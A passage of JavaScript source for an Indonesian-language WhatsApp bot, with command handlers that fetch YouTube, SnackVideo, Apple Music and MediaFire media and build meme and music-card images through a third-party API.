            teksInformasiYoutube += `│ ⬡ ᴅɪᴜᴘʟᴏᴀᴅ : \`${informasiVideoPlayYt.uploadedAt}\`\n`
            teksInformasiYoutube += `╰─⬣\n\n`
            teksInformasiYoutube += `> ⬡ ꜱɪʟᴀᴋᴀɴ ᴘɪʟɪʜ ᴋᴜᴀʟɪᴛᴀꜱ ᴀᴜᴅɪᴏ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ.`
            const tautanThumbnailVideoPlayYt = informasiVideoPlayYt.thumbnail
            let headerDinamisYoutube = null
            try {
              const objekMediaYoutube = await prepareWAMessageMedia(
                { image: { url: tautanThumbnailVideoPlayYt } },
                { upload: sock.waUploadToServer }
              )
              if (objekMediaYoutube && objekMediaYoutube.imageMessage) {
                headerDinamisYoutube = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: objekMediaYoutube.imageMessage
                }
              }
            } catch (errorMediaSoundcloud) {}
            const pesanInteraktifYoutube = {
              body: { text: teksInformasiYoutube.trim() },
              footer: { text: `✦ ʏᴏᴜᴛᴜʙᴇ ᴀᴜᴅɪᴏ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ` },
              ...(headerDinamisYoutube ? { header: headerDinamisYoutube } : {}),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗞𝗨𝗔𝗟𝗜𝗧𝗔𝗦',
                    button_title: '🎧 𝗣𝗜𝗟𝗜𝗛 𝗞𝗨𝗔𝗟𝗜𝗧𝗔𝗦'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '🎧 𝗣𝗜𝗟𝗜𝗛 𝗞𝗨𝗔𝗟𝗜𝗧𝗔𝗦',
                      sections: [
                        {
                          title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗸𝘂𝗮𝗹𝗶𝘁𝗮𝘀 𝗮𝘂𝗱𝗶𝗼',
                          highlight_label: 'ᴘɪʟɪʜ',
                          rows: barisPilihanKualitas
                        }
                      ]
                    })
                  },
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🌐 ʙᴜᴋᴀ ꜱᴜᴍʙᴇʀ ᴀꜱʟɪ`,
                      url: informasiVideoPlayYt.url,
                      merchant_url: informasiVideoPlayYt.url
                    })
                  }
                ]
              }
            }
            const pesanKirimYoutube = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifYoutube
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimYoutube.message, { messageId: pesanKirimYoutube.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorPencarianPlayYt) {
          console.error(errorPencarianPlayYt)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SNACKVIDEO ] -----------------------\\

      case 'snackvideo': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ꜱɴᴀᴄᴋᴠɪᴅᴇᴏ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜱɴᴀᴄᴋᴠɪᴅᴇᴏ ʜᴛᴛᴘꜱ://ꜱ.ꜱɴᴀᴄᴋᴠɪᴅᴇᴏ.ᴄᴏᴍ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)
        try {
          const responApiSnackvideo = await axios.get(`https://api.cuki.biz.id/api/downloader/snackVideo?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
          if (responApiSnackvideo.data && responApiSnackvideo.data.statusCode === 200 && responApiSnackvideo.data.success) {
            const dataSnackvideo = responApiSnackvideo.data.data
            let teksInformasiSnackvideo = `> 乂 *𝗦𝗡𝗔𝗖𝗞𝗩𝗜𝗗𝗘𝗢\n\n`
            teksInformasiSnackvideo += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴠɪᴅᴇᴏ* ]\n`
            teksInformasiSnackvideo += `│ ⬡ ᴀᴜᴛʜᴏʀ : \`${dataSnackvideo.creator.name}\`\n`
            teksInformasiSnackvideo += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${dataSnackvideo.duration}\`\n`
            teksInformasiSnackvideo += `│ ⬡ ᴅɪᴜᴘʟᴏᴀᴅ : \`${dataSnackvideo.uploadDate}\`\n`
            teksInformasiSnackvideo += `│ ⬡ ᴠɪᴇᴡꜱ : \`${dataSnackvideo.interaction.views}\` | ʟɪᴋᴇꜱ : \`${dataSnackvideo.interaction.likes}\`\n`
            teksInformasiSnackvideo += `╰─⬣\n\n`
            teksInformasiSnackvideo += `╭─[ ✦ *ᴅᴇꜱᴋʀɪᴘꜱɪ* ]\n│ ${dataSnackvideo.description.split('\n').join('\n│ ')}\n╰─⬣\n\n`
            teksInformasiSnackvideo += `> ⬡ ᴠɪᴅᴇᴏ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ ᴅᴀɴ ᴅɪᴋɪʀɪᴍ ꜱᴇᴄᴀʀᴀ ʟᴀɴɢꜱᴜɴɢ.`
            const tautanVideoSnackvideo = dataSnackvideo.videoUrl
            const responBufferSnackvideo = await axios.get(tautanVideoSnackvideo, { responseType: 'arraybuffer' })
            const bufferSnackvideoSiapKirim = Buffer.from(responBufferSnackvideo.data, 'binary')
            const objekMediaSnackvideo = await prepareWAMessageMedia({ video: bufferSnackvideoSiapKirim }, { upload: sock.waUploadToServer })
            const interaktifSnackvideo = {
              body: { text: teksInformasiSnackvideo.trim() },
              footer: { text: `✦ sɴᴀᴄᴋᴠɪᴅᴇᴏ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              header: {
                title: '',
                subtitle: '',
                hasMediaAttachment: true,
                videoMessage: objekMediaSnackvideo.videoMessage
              },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  limited_time_offer: {
                    text: `📥 ᴅᴏᴡɴʟᴏᴀᴅ ꜱɴᴀᴄᴋᴠɪᴅᴇᴏ ꜰɪʟᴇ`,
                    url: tautanVideoSnackvideo,
                    copy_code: `SNACKVIDEO-DOWNLOAD`,
                    expiration_time: Date.now() + 86400000
                  }
                }),
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🌐 ʙᴜᴋᴀ ꜱᴜᴍʙᴇʀ ᴀꜱʟɪ`,
                      url: dataSnackvideo.url,
                      merchant_url: dataSnackvideo.url
                    })
                  },
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `📋 ᴄᴏᴘʏ ʟɪɴᴋ ᴠɪᴅᴇᴏ`,
                      id: "copy_link_snackvideo",
                      copy_code: tautanVideoSnackvideo
                    })
                  }
                ]
              }
            }
            const pesanKirimSnackvideo = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interaktifSnackvideo
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimSnackvideo.message, { messageId: pesanKirimSnackvideo.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorSnackvideo) {
          console.error(errorSnackvideo)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

//---------------------[ MUSICAPPLE / APPLEMUSIC ] -----------------------\\

case 'musicapple':
case 'applemusic': {
  if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴀᴘᴘʟᴇ ᴍᴜꜱɪᴄ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴍᴜꜱɪᴄᴀᴘᴘʟᴇ ʜᴛᴛᴘꜱ://ᴍᴜꜱɪᴄ.ᴀᴘᴘʟᴇ.ᴄᴏᴍ/...`', msg)
  if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)

  try {
    const responApiMusicapple = await axios.get(`https://api.cuki.biz.id/api/downloader/musicapple?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)

    if (responApiMusicapple.data && responApiMusicapple.data.statusCode === 200 && responApiMusicapple.data.success) {
      const dataMusicapple = responApiMusicapple.data.data

      let teksInformasiMusicapple = `> 乂 ᴀᴘᴘʟᴇ ᴍᴜꜱɪᴄ\n`
      teksInformasiMusicapple += `╭─[ ✦ ɪɴꜰᴏʀᴍᴀꜱɪ ᴍᴜꜱɪᴋ ]\n`
      teksInformasiMusicapple += `│ ⬡ ᴊᴜᴅᴜʟ : \`${dataMusicapple.title}\`\n`
      teksInformasiMusicapple += `│ ⬡ ᴀʀᴛɪꜱ : \`${dataMusicapple.artist}\`\n`
      teksInformasiMusicapple += `│ ⬡ ᴀʟʙᴜᴍ : \`${dataMusicapple.album}\`\n`
      teksInformasiMusicapple += `│ ⬡ ʀɪʟɪꜱ : \`${dataMusicapple.release_date}\`\n`
      teksInformasiMusicapple += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${dataMusicapple.duration}\`\n`
      teksInformasiMusicapple += `╰─⬣\n`
      teksInformasiMusicapple += `> ⬡ ᴘʀᴇᴠɪᴇᴡ ᴀᴜᴅɪᴏ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ ᴅᴀɴ ᴅɪᴋɪʀɪᴍ ꜱᴇᴄᴀʀᴀ ʟᴀɴɢꜱᴜɴɢ.`

      const tautanAudioMusicapple = dataMusicapple.preview
      const responBufferMusicapple = await axios.get(tautanAudioMusicapple, { responseType: 'arraybuffer' })
      const bufferMusicappleSiapKirim = Buffer.from(responBufferMusicapple.data, 'binary')

      const btn = new Button(sock)

      btn.setImage(dataMusicapple.cover)
      btn.setBody(teksInformasiMusicapple.trim())
      btn.setFooter('✦ ᴀᴘᴘʟᴇ ᴍᴜꜱɪᴄ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ ꜱʏꜱᴛᴇᴍ')

      btn.setContextInfo({
        isForwarded: true,
        forwardingScore: 9999999,
        forwardedNewsletterMessageInfo: {
          newsletterJid: config.channelId,
          newsletterName: config.channelName,
          serverMessageId: 143
        }
      })

      btn.addUrl('🌐 𝗕𝗨𝗞𝗔 𝗗𝗜 𝗔𝗣𝗣𝗟𝗘 𝗠𝗨𝗦𝗜𝗖', dataMusicapple.url)

      await btn.send(jid, { quoted: fakeEventCombo })

      await sock.sendMessage(jid, {
        audio: bufferMusicappleSiapKirim,
        mimetype: 'audio/mp4',
        ptt: false,
        contextInfo: {
          isForwarded: true,
          forwardingScore: 9999999,
          forwardedNewsletterMessageInfo: {
            newsletterJid: config.channelId,
            newsletterName: config.channelName,
            serverMessageId: 143
          }
        }
      }, { quoted: fakeEventCombo })

    } else {
      await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
    }
  } catch (errorMusicapple) {
    console.error(errorMusicapple)
    await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
  }

  await reactDone()
  break
}

//---------------------[ MEDIAFIRE ] -----------------------\\

case 'mediafire': {
  if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴍᴇᴅɪᴀꜰɪʀᴇ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴍᴇᴅɪᴀꜰɪʀᴇ ʜᴛᴛᴘꜱ://ᴡᴡᴡ.ᴍᴇᴅɪᴀꜰɪʀᴇ.ᴄᴏᴍ/...`', msg)
  if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)

  try {
    const responApiMediafire = await axios.get(`https://api.cuki.biz.id/api/downloader/mediafire?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)

    if (responApiMediafire.data && responApiMediafire.data.statusCode === 200 && responApiMediafire.data.success) {
      const metadataMediafire = responApiMediafire.data.data.file
      const tautanUnduhMediafire = responApiMediafire.data.data.download.url

      let teksInformasiMediafire = `> 乂 ᴍᴇᴅɪᴀꜰɪʀᴇ\n`
      teksInformasiMediafire += `╭─[ ✦ ɪɴꜰᴏʀᴍᴀꜱɪ ꜰɪʟᴇ ]\n`
      teksInformasiMediafire += `│ ⬡ ɴᴀᴍᴀ ꜰɪʟᴇ : \`${metadataMediafire.name}\`\n`
      teksInformasiMediafire += `│ ⬡ ᴜᴋᴜʀᴀɴ : \`${metadataMediafire.size}\`\n`
      teksInformasiMediafire += `│ ⬡ ᴛɪᴘᴇ : \`${metadataMediafire.type}\`\n`
      teksInformasiMediafire += `│ ⬡ ᴇxᴛᴇɴꜱɪᴏɴ : \`.${metadataMediafire.extension}\`\n`
      teksInformasiMediafire += `╰─⬣\n`
      teksInformasiMediafire += `> ⬡ ꜱɪʟᴀᴋᴀɴ ɢᴜɴᴀᴋᴀɴ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴᴅᴏᴡɴʟᴏᴀᴅ ꜰɪʟᴇ ᴀᴛᴀᴜ ᴍᴇᴍʙᴜᴋᴀ ʟɪɴᴋɴʏᴀ. ᴊɪᴋᴀ ꜰɪʟᴇ ᴛᴇʀʟᴀʟᴜ ʙᴇꜱᴀʀ, ɢᴜɴᴀᴋᴀɴ ᴛᴏᴍʙᴏʟ ᴜʀʟ.`

      const btn = new Button(sock)

      btn.setImage(config.menuImage)
      btn.setBody(teksInformasiMediafire.trim())
      btn.setFooter('✦ ᴍᴇᴅɪᴀꜰɪʀᴇ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ ꜱʏꜱᴛᴇᴍ')

      btn.setContextInfo({
        isForwarded: true,
        forwardingScore: 9999999,
        forwardedNewsletterMessageInfo: {
          newsletterJid: config.channelId,
          newsletterName: config.channelName,
          serverMessageId: 143
        }
      })

      btn.addUrl('𝗗𝗢𝗪𝗡𝗟𝗢𝗔𝗗 𝗩𝗜𝗔 𝗨𝗥𝗟', tautanUnduhMediafire)
      btn.addCopy('𝗖𝗢𝗣𝗬 𝗟𝗜𝗡𝗞', tautanUnduhMediafire)

      await btn.send(jid, { quoted: fakeEventCombo })

      try {
        if (metadataMediafire.sizeBytes <= 50000000) {
          await sock.sendMessage(jid, {
            document: { url: tautanUnduhMediafire },
            mimetype: 'application/octet-stream',
            fileName: metadataMediafire.name,
            caption: `> ⬡ ꜰɪʟᴇ : ${metadataMediafire.name}\n> ⬡ ᴜᴋᴜʀᴀɴ : ${metadataMediafire.size}`,
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: fakeEventCombo })
        }
      } catch (errorUploadMediafire) {
        console.error(errorUploadMediafire)
        await sock.sendMessage(jid, { text: `> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢɪʀɪᴍ ꜰɪʟᴇ ꜱᴇᴄᴀʀᴀ ʟᴀɴɢꜱᴜɴɢ. ꜱɪʟᴀᴋᴀɴ ɢᴜɴᴀᴋᴀɴ ʟɪɴᴋ ᴅɪ ᴀᴛᴀꜱ ᴜɴᴛᴜᴋ ᴍᴇɴᴅᴏᴡɴʟᴏᴀᴅ.` }, { quoted: fakeEventCombo })
      }
    } else {
      await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
    }
  } catch (errorMediafire) {
    console.error(errorMediafire)
    await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
  }

  await reactDone()
  break
}

      //---------------------[ MEMEGEN ] -----------------------\\

      case 'memegen': {
        const _msgValsMeme = Object.values(msg.message || {})
        const ctxInfoMeme = _msgValsMeme.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quotedMeme = ctxInfoMeme?.quotedMessage || null
        let imageUrlMeme = ''
        let topTextMeme = ''
        let bottomTextMeme = ''
        if (quotedMeme && (quotedMeme.imageMessage || quotedMeme.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const stream = await downloadContentFromMessage(quotedMeme.imageMessage || quotedMeme.documentMessage, 'image')
          let buffer = Buffer.from([])
          for await (const chunk of stream) { buffer = Buffer.concat([buffer, chunk]) }
          imageUrlMeme = await uploadToImgBB(buffer)
          const parts = text.split('|').map(s => s.trim())
          topTextMeme = parts[0] || ''
          bottomTextMeme = parts[1] || ''
        } else {
          const parts = text.split('|').map(s => s.trim())
          topTextMeme = parts[0]
          bottomTextMeme = parts[1]
          imageUrlMeme = parts[2]
        }
        if (!topTextMeme || !bottomTextMeme || !imageUrlMeme) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴅᴇɴɢᴀɴ ʀᴇᴘʟʏ ꜰᴏᴛᴏ : `.ᴍᴇᴍᴇɢᴇɴ ᴛᴇᴋꜱ ᴀᴛᴀꜱ | ᴛᴇᴋꜱ ʙᴀᴡᴀʜ`\n> ⬡ ᴅᴇɴɢᴀɴ ᴜʀʟ : `.ᴍᴇᴍᴇɢᴇɴ ᴛᴇᴋꜱ ᴀᴛᴀꜱ | ᴛᴇᴋꜱ ʙᴀᴡᴀʜ | ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/canvas/memegen?apikey=${cukiApiKey}&imageUrl=${encodeURIComponent(imageUrlMeme)}&topText=${encodeURIComponent(topTextMeme)}&bottomText=${encodeURIComponent(bottomTextMeme)}`)
          if (response.data && response.data.statusCode === 200) {
            const resultUrl = response.data.results.url
            await sendImage(sock, jid, resultUrl, `> 乂 *ᴍᴇᴍᴇɢᴇɴ\n> ᴛᴇᴋꜱ ᴀᴛᴀꜱ : \`${topTextMeme}\`\n> ᴛᴇᴋꜱ ʙᴀᴡᴀʜ : \`${bottomTextMeme}\``, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ MUSICCARD / MUSIC-CARD ] -----------------------\\

      case 'musiccard':
      case 'music-card': {
        const _msgValsMusic = Object.values(msg.message || {})
        const ctxInfoMusic = _msgValsMusic.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quotedMusic = ctxInfoMusic?.quotedMessage || null
        let coverUrlMusic = ''
        let titleMusic = ''
        let artistMusic = ''
        if (quotedMusic && (quotedMusic.imageMessage || quotedMusic.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const stream = await downloadContentFromMessage(quotedMusic.imageMessage || quotedMusic.documentMessage, 'image')
          let buffer = Buffer.from([])
          for await (const chunk of stream) { buffer = Buffer.concat([buffer, chunk]) }
          coverUrlMusic = await uploadToImgBB(buffer)
          const parts = text.split('|').map(s => s.trim())
          titleMusic = parts[0] || 'Unknown Title'
          artistMusic = parts[1] || 'Unknown Artist'
        } else {
          const parts = text.split('|').map(s => s.trim())
          titleMusic = parts[0]
          artistMusic = parts[1]
          coverUrlMusic = parts[2]
        }
        if (!titleMusic || !artistMusic || !coverUrlMusic) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴅᴇɴɢᴀɴ ʀᴇᴘʟʏ ꜰᴏᴛᴏ : `.ᴍᴜꜱɪᴄᴄᴀʀᴅ ᴊᴜᴅᴜʟ | ᴀʀᴛɪꜱ`\n> ⬡ ᴅᴇɴɢᴀɴ ᴜʀʟ : `.ᴍᴜꜱɪᴄᴄᴀʀᴅ ᴊᴜᴅᴜʟ | ᴀʀᴛɪꜱ | ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/music-card?apikey=${cukiApiKey}&judul=${encodeURIComponent(titleMusic)}&artis=${encodeURIComponent(artistMusic)}&cover=${encodeURIComponent(coverUrlMusic)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ᴍᴜꜱɪᴄ ᴄᴀʀᴅ\n> ᴊᴜᴅᴜʟ : \`${titleMusic}\`\n> ᴀʀᴛɪꜱ : \`${artistMusic}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ STARBOY ] -----------------------\\

      case 'starboy': {
        const _msgValsStarboy = Object.values(msg.message || {})
        const ctxInfoStarboy = _msgValsStarboy.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quotedStarboy = ctxInfoStarboy?.quotedMessage || null
        let imageUrlStarboy = text.trim()
        if (quotedStarboy && (quotedStarboy.imageMessage || quotedStarboy.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const stream = await downloadContentFromMessage(quotedStarboy.imageMessage || quotedStarboy.documentMessage, 'image')
          let buffer = Buffer.from([])
          for await (const chunk of stream) { buffer = Buffer.concat([buffer, chunk]) }
          imageUrlStarboy = await uploadToImgBB(buffer)
        }
        if (!imageUrlStarboy) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ꜱᴛᴀʀʙᴏʏ`\n> ⬡ ᴀᴛᴀᴜ ɢᴜɴᴀᴋᴀɴ ᴜʀʟ : `.ꜱᴛᴀʀʙᴏʏ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/starboy?apikey=${cukiApiKey}&image=${encodeURIComponent(imageUrlStarboy)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ꜱᴛᴀʀʙᴏʏ — ᴄᴀɴᴠᴀꜱ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SUSUORIGINAL / SUSU-ORIGINAL ] -----------------------\\

      case 'susuoriginal':
      case 'susu-original': {
        const _msgValsSusuOri = Object.values(msg.message || {})
        const ctxInfoSusuOri = _msgValsSusuOri.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quotedSusuOri = ctxInfoSusuOri?.quotedMessage || null
        let imageUrlSusuOri = text.trim()
        if (quotedSusuOri && (quotedSusuOri.imageMessage || quotedSusuOri.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const stream = await downloadContentFromMessage(quotedSusuOri.imageMessage || quotedSusuOri.documentMessage, 'image')
          let buffer = Buffer.from([])
          for await (const chunk of stream) { buffer = Buffer.concat([buffer, chunk]) }
          imageUrlSusuOri = await uploadToImgBB(buffer)
        }
        if (!imageUrlSusuOri) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ꜱᴜꜱᴜᴏʀɪɢɪɴᴀʟ`\n> ⬡ ᴀᴛᴀᴜ ɢᴜɴᴀᴋᴀɴ ᴜʀʟ : `.ꜱᴜꜱᴜᴏʀɪɢɪɴᴀʟ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/susu-original?apikey=${cukiApiKey}&image=${encodeURIComponent(imageUrlSusuOri)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ꜱᴜꜱᴜ ᴏʀɪɢɪɴᴀʟ — ᴄᴀɴᴠᴀꜱ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
